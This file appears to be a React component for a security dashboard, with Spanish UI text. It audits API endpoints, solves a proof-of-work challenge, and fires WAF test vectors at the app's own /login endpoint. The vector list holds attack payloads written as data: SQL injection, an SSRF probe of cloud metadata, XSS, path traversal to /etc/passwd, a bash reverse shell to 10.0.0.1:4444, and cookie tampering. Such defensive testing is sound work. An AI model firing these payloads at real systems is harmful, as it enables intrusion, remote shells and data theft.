import { pushAttackAlert } from "./AttackNotificationBar"
import { useState } from "react"
import type { FormEvent } from "react"

const HTTP_METHODS: readonly string[] = ["GET", "POST", "PUT", "DELETE", "PATCH"]
const DEFAULT_URL = "http://127.0.0.1:8000/api/"
const URL_INPUT_RE = /^https?:\/\/\S+$/i

interface WafVector {
  id: string
  label: string
  username: string
  password: string
}

const WAF_VECTORS: readonly WafVector[] = [
  { id: "sqli", label: "SQLi", username: "\x27 OR 1=1 --", password: "test" },
  { id: "ssrf", label: "SSRF", username: "admin", password: "http://169.254.169.254/latest/meta-data/" },
  { id: "xss", label: "XSS", username: "<script>alert(1)</script>", password: "test" },
  { id: "fuzz", label: "Fuzzing", username: "../../../../etc/passwd?FUZZ=%00", password: "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" },
  { id: "rce", label: "Reverse Shell", username: "admin", password: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1" },
  { id: "cookie", label: "Cookie Tampering", username: "admin", password: "admin=true; role=admin" },
]

interface ApiSelectProps {
  thinking: boolean
  onSendChat: (order: string) => void
  onSendAuditApi: (method: string, url: string, bearer: string | null) => void
  onClose: () => void
}

async function sha256Hex(text: string): Promise<string> {
  const bytes = new TextEncoder().encode(text)
  const digest = await crypto.subtle.digest("SHA-256", bytes)
  return Array.from(new Uint8Array(digest))
    .map((b) => b.toString(16).padStart(2, "0"))
    .join("")
}

export default function ApiSelect({ thinking, onSendChat, onSendAuditApi, onClose }: ApiSelectProps) {
  const [method, setMethod] = useState<string>("GET")
  const [url, setUrl] = useState<string>(DEFAULT_URL)
  const [bearer, setBearer] = useState<string>("")
  const [socBusy, setSocBusy] = useState<boolean>(false)
  const [socOutput, setSocOutput] = useState<string | null>(null)

  function composeOrder(): string | null {
    const trimmed = url.trim()
    if (!URL_INPUT_RE.test(trimmed)) return null
    return `audita el endpoint ${method} ${trimmed}`
  }

  function handleDirect(): void {
    const order = composeOrder()
    if (order === null || thinking) return
    const trimmedBearer = bearer.trim()
    onSendAuditApi(method, url.trim(), trimmedBearer.length > 0 ? trimmedBearer : null)
    setBearer("")
  }

  function handleChat(event: FormEvent<HTMLFormElement>): void {
    event.preventDefault()
    const order = composeOrder()
    if (order === null || thinking) return
    onSendChat(order)
  }

  async function runWafVector(vector: WafVector): Promise<void> {
    if (socBusy) return
    setSocBusy(true)
    setSocOutput(`Disparando vector WAF [${vector.label}] con la IP real de tu equipo contra POST /login…`)
    try {
      const res = await fetch("/login", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "X-Hermes-Vector": vector.label,
        },
        body: JSON.stringify({
          username: vector.username,
          password: vector.password,
        }),
      })
      const raw = await res.text()
      let detail = raw
      try {
        const parsed = JSON.parse(raw) as Record<string, unknown>
        detail = JSON.stringify(parsed, null, 2)
      } catch {
        // texto plano
      }
      setSocOutput(
        `[WAF · ${vector.label}] HTTP ${res.status} ${res.status === 403 ? "BLOQUEADO + IP REAL BANEADA" : ""}\n${detail}`,
      )
      if (res.status === 403 || res.status === 429) {
        pushAttackAlert({
          vector: `WAF · ${vector.label}`,
          source: "POST /login (Simulador)",
          ip: "IP real cliente",
          status: res.status,
          detail: detail.slice(0, 140),
        })
      }
    } catch (err) {
      setSocOutput(`[WAF · ${vector.label}] Error de red: ${String(err)}`)
    } finally {
      setSocBusy(false)
    }
  }

  async function handleUnbanMyIp(): Promise<void> {
    if (socBusy) return
    setSocBusy(true)
    try {
      const listRes = await fetch("/security/banned-ips")
      const items = (await listRes.json()) as Array<{ ip_address?: string; ip?: string }>
      const unbanned: string[] = []
      for (const item of items) {
        const targetIp = item.ip_address ?? item.ip
        if (targetIp) {
          await fetch(`/security/banned-ips/${encodeURIComponent(targetIp)}`, { method: "DELETE" })
          unbanned.push(targetIp)
        }
      }
      setSocOutput(
        unbanned.length > 0
          ? `[WAF] Desbaneadas tus IPs reales: ${unbanned.join(", ")}`
          : "[WAF] No había IPs bloqueadas activas.",
      )
    } catch (err) {
      setSocOutput(`[WAF] Error al desbanear: ${String(err)}`)
    } finally {
      setSocBusy(false)
    }
  }

  async function handleVerifyPow(): Promise<void> {
    if (socBusy) return
    setSocBusy(true)
    setSocOutput("Solicitando reto PoW real → GET /auth/challenge…")
    try {
      const chRes = await fetch("/auth/challenge")
      const chData = (await chRes.json()) as { challenge_token?: string; difficulty?: number }
      const token = chData.challenge_token ?? ""
      const difficulty = Math.max(0, Number(chData.difficulty ?? 0))
      const prefix = "0".repeat(difficulty)

      let nonce = 0
      let hash = ""
      const t0 = performance.now()
      while (true) {
        hash = await sha256Hex(`${token}:${nonce}`)
        if (hash.startsWith(prefix)) break
        nonce += 1
      }
      const ms = Math.round(performance.now() - t0)

      const loginRes = await fetch("/login", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          username: "admin",
          password: "pow_verification_check",
          challenge_token: token,
          challenge_solution: String(nonce),
        }),
      })
      const loginBody = await loginRes.text()
      setSocOutput(
        [
          `[Proof-of-Work Verificado en ${ms} ms]`,
          `• challenge_token: ${token}`,
          `• difficulty: ${difficulty} (prefijo "${prefix}")`,
          `• nonce resuelto: ${nonce}`,
          `• SHA-256: ${hash}`,
          `• POST /login → HTTP ${loginRes.status}: ${loginBody}`,
        ].join("\n"),
      )
    } catch (err) {
      setSocOutput(`[PoW] Error: ${String(err)}`)
    } finally {
      setSocBusy(false)
    }
  }

  return (
    <form className="apiselect" aria-label="Auditar API o endpoint" onSubmit={handleChat}>
      <div className="apiselect__methods" role="group" aria-label="Método HTTP">
        {HTTP_METHODS.map((candidate) => (
          <button
            key={candidate}
            type="button"
            className={`apiselect__method${method === candidate ? " apiselect__method--active" : ""}`}
            aria-pressed={method === candidate}
            onClick={() => setMethod(candidate)}
          >
            {candidate}
          </button>
        ))}
      </div>
      <div className="apiselect__row">
        <input
          className="apiselect__url"
          value={url}
          onChange={(event) => setUrl(event.target.value)}
          placeholder="http://127.0.0.1:8000/api/…"
          aria-label="URL del endpoint objetivo"
          autoComplete="off"
          spellCheck={false}
        />
        <input
          className="apiselect__token"
          type="password"
          value={bearer}
          onChange={(event) => setBearer(event.target.value)}
          placeholder="bearer opcional · vacío = anónimo"
          aria-label="Bearer opcional para el sondeo del endpoint"
          autoComplete="off"
          spellCheck={false}
        />
      </div>
      <div className="apiselect__actions">
        <button type="submit" className="btn" disabled={thinking}>
          → /chat · sin token
        </button>
        <button type="button" className="btn btn--primary" onClick={handleDirect} disabled={thinking}>
          → POST /audit-api
        </button>
        <button
          type="button"
          className="btn"
          disabled={thinking}
          onClick={() => {
            setMethod("GET")
            setUrl("http://127.0.0.1:8000/api/iam/telemetry")
            onSendAuditApi("GET", "http://127.0.0.1:8000/api/iam/telemetry", null)
          }}
        >
          Auditar URL
        </button>
        <button type="button" className="btn" onClick={handleVerifyPow} disabled={socBusy}>
          🔐 Verificar PoW
        </button>
        <button type="button" className="btn btn--ghost" onClick={onClose} disabled={thinking}>
          cerrar ✕
        </button>
      </div>

      <div className="apiselect__actions" style={{ marginTop: "0.5rem", flexWrap: "wrap" }}>
        <span style={{ fontSize: "0.75rem", opacity: 0.85, alignSelf: "center" }}>
          Simulador WAF (/login · IP real):
        </span>
        {WAF_VECTORS.map((v) => (
          <button
            key={v.id}
            type="button"
            className="btn"
            disabled={socBusy}
            onClick={() => void runWafVector(v)}
          >
            {v.label}
          </button>
        ))}
        <button type="button" className="btn btn--ghost" disabled={socBusy} onClick={() => void handleUnbanMyIp()}>
          ↺ desbanear mi IP
        </button>
      </div>

      {socOutput !== null && (
        <pre
          style={{
            marginTop: "0.6rem",
            padding: "0.6rem",
            background: "rgba(0, 20, 10, 0.85)",
            border: "1px solid #00ff66",
            color: "#a8ffcb",
            fontSize: "0.78rem",
            whiteSpace: "pre-wrap",
            wordBreak: "break-word",
          }}
        >
          {socOutput}
        </pre>
      )}

      <p className="apiselect__hint">
        Audita endpoints/URLs, verifica el reto PoW y dispara los 6 vectores WAF usando la IP real
        de tu equipo. Pulsa «desbanear mi IP» entre pruebas para capturar cada bloqueo.
      </p>
    </form>
  )
}
